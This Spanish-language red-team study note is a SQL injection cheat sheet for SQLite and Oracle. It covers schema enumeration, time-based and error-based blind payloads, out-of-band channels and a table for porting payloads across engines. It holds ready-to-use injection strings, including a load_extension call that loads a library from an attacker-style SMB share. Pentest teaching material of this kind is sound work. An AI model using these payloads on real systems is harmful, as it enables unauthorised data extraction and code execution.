---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "SQLite y Oracle rompen los payloads de MySQL por catálogo y sintaxis: sin information_schema, sin SELECT suelto, con sus propias vías a fichero y RCE"
Fecha de actualización: 2026-12-10
Nota previa: "[[12 - SQLi en APIs, JSON y GraphQL]]"
Nota siguiente: "[[14 - Truncation y type juggling en autenticación]]"
Area: "[[SQLi Avanzado.base|SQLi Avanzado]]"
---
Tras MySQL, MSSQL y PostgreSQL quedan dos motores que aparecen lo suficiente como para que un payload copiado falle de formas desconcertantes: **SQLite** (ubicuo en móvil, IoT, Electron y apps embebidas) y **Oracle** (grandes empresas y ERPs). No fallan porque la inyección no exista, sino porque su **catálogo y su sintaxis** son distintos. Esta nota es la referencia para no quedarse atascado al reconocer uno de los dos.

# SQLite: el motor que llevas en el bolsillo

SQLite es una librería embebida, no un servidor: una sola base por fichero, sin usuarios ni privilegios de red. Eso cambia el objetivo —no hay "superusuario" ni `xp_cmdshell`— pero sigue habiendo datos que volcar y, a veces, RCE.

**Enumeración (no hay `information_schema`):**

```sql
-- todas las tablas y su DDL completo de una vez
' UNION SELECT group_concat(sql),NULL FROM sqlite_master WHERE type='table'-- -
-- columnas de una tabla concreta
' UNION SELECT group_concat(name),NULL FROM pragma_table_info('users')-- -
```

<mark style="background: #ADCCFFA6;">`sqlite_master` guarda el `CREATE TABLE` entero en su columna `sql`</mark>, así que una sola consulta te da el esquema completo con todas las columnas — más cómodo que iterar por `information_schema`.

**Fingerprint:** `sqlite_version()` devuelve la versión; la concatenación es `||`; `SELECT` suelto funciona (no exige `FROM`).

**Blind sin función de espera:** SQLite no tiene `SLEEP`. El retardo se fuerza con trabajo de CPU:

```sql
' AND 1=randomblob(1000000000)-- -                         -- time-based por carga
' AND 1=(SELECT CASE WHEN (<cond>) THEN randomblob(100000000) ELSE 1 END)-- -
```

**Error condicional** (cuando no hay contenido ni tiempo), usando una función que falla:

```sql
' AND CASE WHEN (<cond>) THEN 1 ELSE load_extension(1) END-- -   -- error si la cond es falsa
' AND (SELECT CASE WHEN (<cond>) THEN 1 ELSE json('') END)-- -   -- más corto; json inválido -> error
```

> [!danger]+ `load_extension` y RCE en SQLite
> SQLite puede cargar extensiones nativas (`.so`/`.dll`) que ejecutan código, lo que sería RCE directo. Pero <mark style="background: #FF5582A6;">`load_extension` está **deshabilitado por defecto**</mark> en la librería: hay que habilitarlo explícitamente en tiempo de compilación o con `enable_load_extension(1)` desde la API del lenguaje anfitrión, algo que una inyección SQL pura no puede hacer. Donde el desarrollador lo haya activado, `load_extension('\\10.10.15.2\share\evil')` carga una librería por ruta UNC/SMB. Es raro, pero cuando se da, es ejecución de código.

> [!warning]+
> Las *stacked queries* en SQLite dependen de la API del lenguaje anfitrión: `sqlite3_exec()` de C permite varias sentencias por llamada, pero muchos bindings (el `sqlite3` de Python, por ejemplo, con `execute()`) ejecutan **solo la primera**. No asumas que puedes apilar un `; DROP`.

# Oracle: el que exige `FROM dual`

Oracle es el motor que más rompe payloads por dos peculiaridades sintácticas:

1. <mark style="background: #FF5582A6;">**Todo `SELECT` necesita un `FROM`**</mark>. `SELECT 1` falla; hay que escribir `SELECT 1 FROM dual` (`dual` es una tabla ficticia de una fila). Un `UNION SELECT NULL` copiado de MySQL da `ORA-00923: FROM keyword not found`.
2. **No existe `information_schema`.** El catálogo son las vistas `ALL_*`/`USER_*`.

**Enumeración:**

```sql
' UNION SELECT table_name,NULL FROM all_tables-- -
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'-- -
' UNION SELECT banner,NULL FROM v$version-- -                 -- fingerprint
```

Ojo: los nombres de objeto en Oracle son **mayúsculas** por defecto, así que `WHERE table_name='users'` no encuentra nada; tiene que ser `'USERS'`.

**Blind por tiempo** (no hay `SLEEP` ni `WAITFOR`):

```sql
' AND 1=(SELECT CASE WHEN (<cond>) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END FROM dual)-- -
```

**Out-of-band** (histórico pero potente): Oracle podía disparar DNS/HTTP con `UTL_INADDR`, `UTL_HTTP`, `HTTPURITYPE` o un `extractvalue` con una entidad XML externa. <mark style="background: #FFB8EBA6;">Desde 11g estas funciones están reguladas por **ACLs de red** (`DBMS_NETWORK_ACL_ADMIN`)</mark>, así que funcionan solo si el DBA concedió el permiso — cada vez menos.

**Concatenación y comentarios:** `||` para concatenar, `--` y `/* */` para comentar (sin `#`).

# Tabla de rescate: reconocer y portar

Cuando un payload "no funciona", esta tabla dice por qué:

| Síntoma / necesidad | MySQL | PostgreSQL | MSSQL | Oracle | SQLite |
| - | - | - | - | - | - |
| `SELECT` sin tabla | OK | OK | OK | **`FROM dual`** | OK |
| Catálogo | `information_schema` | `information_schema`/`pg_*` | `information_schema`/`sys.*` | `ALL_TABLES` | `sqlite_master` |
| Concatenar | `CONCAT`/espacio | `\|\|` | `+` | `\|\|` | `\|\|` |
| Comentario `#` | Sí | No | No | No | No |
| Espera | `SLEEP` | `pg_sleep` | `WAITFOR` | `DBMS_PIPE.RECEIVE_MESSAGE` | `randomblob` |
| Case de identificadores | según FS | minúsculas | insensible | **MAYÚSCULAS** | insensible |

<mark style="background: #8000E1A6;">El `fingerprint` más rápido para distinguir estos dos del resto</mark>: si `||` concatena **y** `SELECT 1` falla pidiendo `FROM`, es Oracle; si `||` concatena y `sqlite_version()` responde, es SQLite.

Cambiando de motor a mecanismo, queda una familia de bypass de autenticación que no explota la sintaxis SQL sino cómo el motor **coacciona tipos y trunca cadenas**: [[14 - Truncation y type juggling en autenticación]].

> [!info]+ Fuentes
> - [SQLite — `sqlite_master`](https://www.sqlite.org/schematab.html) · [`load_extension`](https://www.sqlite.org/lang_corefunc.html#load_extension) (deshabilitada por defecto) · [`pragma_table_info`](https://www.sqlite.org/pragma.html#pragma_table_info)
> - [Oracle — The DUAL table](https://docs.oracle.com/en/database/oracle/oracle-database/19/sqlrf/Selecting-from-the-DUAL-Table.html) · [`DBMS_NETWORK_ACL_ADMIN`](https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/DBMS_NETWORK_ACL_ADMIN.html) (ACLs de red desde 11g)
> - [PortSwigger — SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet) (sintaxis por motor)
